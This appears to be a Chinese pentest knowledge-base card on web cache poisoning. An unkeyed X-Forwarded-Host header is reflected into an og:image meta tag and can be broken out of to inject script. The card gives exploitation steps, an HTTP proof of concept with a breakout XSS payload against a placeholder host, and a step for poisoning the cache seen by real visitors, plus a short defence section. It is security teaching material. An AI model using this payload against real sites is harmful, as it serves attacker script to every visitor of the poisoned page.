---
id: web-generic-cache-poisoning-xfh-og-image-meta-attribute-breakout-xss
title: 未键 X-Forwarded-Host 注入 og:image meta 属性：闭合属性注入 <script> 的缓存投毒 XSS，no-cache 响应仍被 CDN 缓存，以 cache buster 参数隔离验证、DNS CNAME 确认 CDN
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-xfh-og-image-meta-attribute-breakout-xss
tags:
- web
- cache-poisoning
- x-forwarded-host
- unkeyed-header
- xss
- meta-tag
- cdn
- akamai
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:01:38+08:00'
  notes: '已对照原文核对：X-Forwarded-Host 拼进 og:image meta 属性、a."><script>alert(1)</script> 闭合注入、Cache-Control: public, no-cache 仍被 CDN 缓存、CNAME 指向 edgekey 域确认 CDN 均与原文一致；目标域用 www.target.example 占位，无真实研究者/目标站点名。未实测。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-xfh-og-image-meta-attribute-breakout-xss/
draft: false
kb_aliases:
- 基础缓存投毒
- X-Forwarded-Host og:image 投毒
- meta 属性闭合缓存投毒
- Cache-Control no-cache 仍被缓存
- 缓存投毒 XSS
- basic cache poisoning
- CNAME 识别 CDN 缓存
---

## 一句话结论

当主页把未键的 `X-Forwarded-Host` 拼进 `<meta property="og:image" content="https://<XFH>/cms/social.png" />` 时，把该头设为 `a."><script>alert(1)</script>` 即可闭合属性注入脚本；尽管响应带 `Cache-Control: public, no-cache`，该响应仍被 CDN 缓存并在后续无恶意头的请求中继续返回。用 `?dontpoisoneveryone=1` 这类 cache buster 参数隔离验证，再对无参数主页投毒；对域名做 DNS 查询看到 CNAME 指向 CDN 边缘域即可确认缓存层。

## 原理

- **未键输入与反射点**：`X-Forwarded-Host` 不在缓存键中，但被后端用来生成 Open Graph 图片的绝对 URL，于是它的值进入 HTML 属性。
- **属性逃逸**：`content="https://<XFH>/cms/social.png"` 中值被包在双引号内，用 `a.">` 闭合 `content` 和 `<meta>` 标签，再接 `<script>alert(1)</script>` 即得：`<meta property="og:image" content="https://a."><script>alert(1)</script>"/>`，任何人打开被缓存页面都执行任意 JS。
- **no-cache 不等于不缓存**：该响应的 `Cache-Control: public, no-cache` 会让多数人以为不会缓存，但实测 CDN 仍然保存并重放了它——所以不要被这个头吓退，直接复验。
- **复验方式**：对同一 URL（此例带 cache buster 参数）重发**不带**恶意头的请求，如果响应体里仍是恶意内容，说明已被缓存；再在另一台机器的浏览器直接访问确认（不是本机浏览器缓存）。
- **确认 CDN**：响应头里可能没有任何缓存标识，但对域名做 DNS 解析会发现 `www.<target>` 是 `www.<target>.edgekey.net` 的 CNAME——指向 CDN（Akamai 的 edgekey 域），说明存在边缘缓存。
- **避免误伤**：用带唯一查询参数（如 `dontpoisoneveryone=1`）的 URL 验证时，只有该 URL 的缓存被投毒，不会影响真实访客；真正打主页要在缓存过期后成为第一个请求者（见关联的过期窗口卡）。

## 触发条件

- 目标前面有 CDN/共享缓存，且会把无参数主页等公共页面缓存。
- `X-Forwarded-Host`（或同类头）不参与缓存键，却被用于生成 HTML 中的 URL/属性值。
- 反射点处在 HTML 属性/元素上下文，可用引号和 `>` 逃逸（无 CSP 拦截内联脚本）。

## 利用步骤

1. 用 Param Miner 或手工把 `X-Forwarded-Host` 设为 canary，观察响应中出现 `https://canary/...` 的反射点（如 `og:image`）。
2. 构造属性逃逸 payload：`X-Forwarded-Host: a."><script>alert(1)</script>`，确认带 cache buster 的 URL（如 `?cb=1` 或 `?dontpoisoneveryone=1`）响应里出现可执行脚本。
3. 复验缓存：对同一 URL 不带恶意头重发，响应仍是投毒内容；再从另一台机器访问确认。
4. 解析域名 CNAME（如 DNS 查询得到 `*.edgekey.net`）确认 CDN 缓存层的存在。
5. 等目标 URL 缓存过期后（或按 Age/max-age 计算窗口）第一个发送恶意请求，使真实访客命中被投毒版本。

## PoC

```http
# 1) canary 探测
GET /en?cb=1 HTTP/1.1
Host: www.target.example
X-Forwarded-Host: canary

# 响应：
# Cache-Control: public, no-cache
# <meta property="og:image" content="https://canary/cms/social.png" />

# 2) 属性逃逸 payload
GET /en?dontpoisoneveryone=1 HTTP/1.1
Host: www.target.example
X-Forwarded-Host: a."><script>alert(1)</script>

# 响应：
# <meta property="og:image" content="https://a."><script>alert(1)</script>"/>

# 3) 复验：不带恶意头重发，仍是投毒响应
GET /en?dontpoisoneveryone=1 HTTP/1.1
Host: www.target.example
```

```text
# 4) 确认 CDN（CNAME）
www.target.example.  CNAME  www.target.example.edgekey.net.
```

## 变体与关联

- 方法论与工具：[[web-generic-cache-poisoning-methodology-param-miner-unkeyed-input-cache-buster-inject-verify]]。
- 下一步（避免误伤地打真实主页）：[[web-generic-cache-poisoning-age-max-age-expiry-window-discreet-first-request-poison]]。
- 同族未键 XFH 投毒（不同载体）：[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]（script src）、[[web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss]]（data.host JSON）、[[web-generic-cache-poisoning-vary-user-agent-selective-targeted-poisoning]]。
- 变体：反射点可以是 canonical/link/og:url 等任何属性；payload 也不限于 `<script>`，可换成 `<iframe onload=>` 等属性型向量。

## 检测与防御

- **缓存层**：把 `X-Forwarded-Host` 等影响响应的头纳入缓存键或直接剥离；对未知头请求绕过缓存。
- **应用层**：不信任请求头生成 URL；对属性值做 HTML 编码；部署 CSP 禁止内联脚本。
- **检测**：缓存响应中出现 `<script>`/异常属性闭合；同一 URL 的缓存内容含非官方域名；DNS/日志中出现针对 `og:image` 的探测。
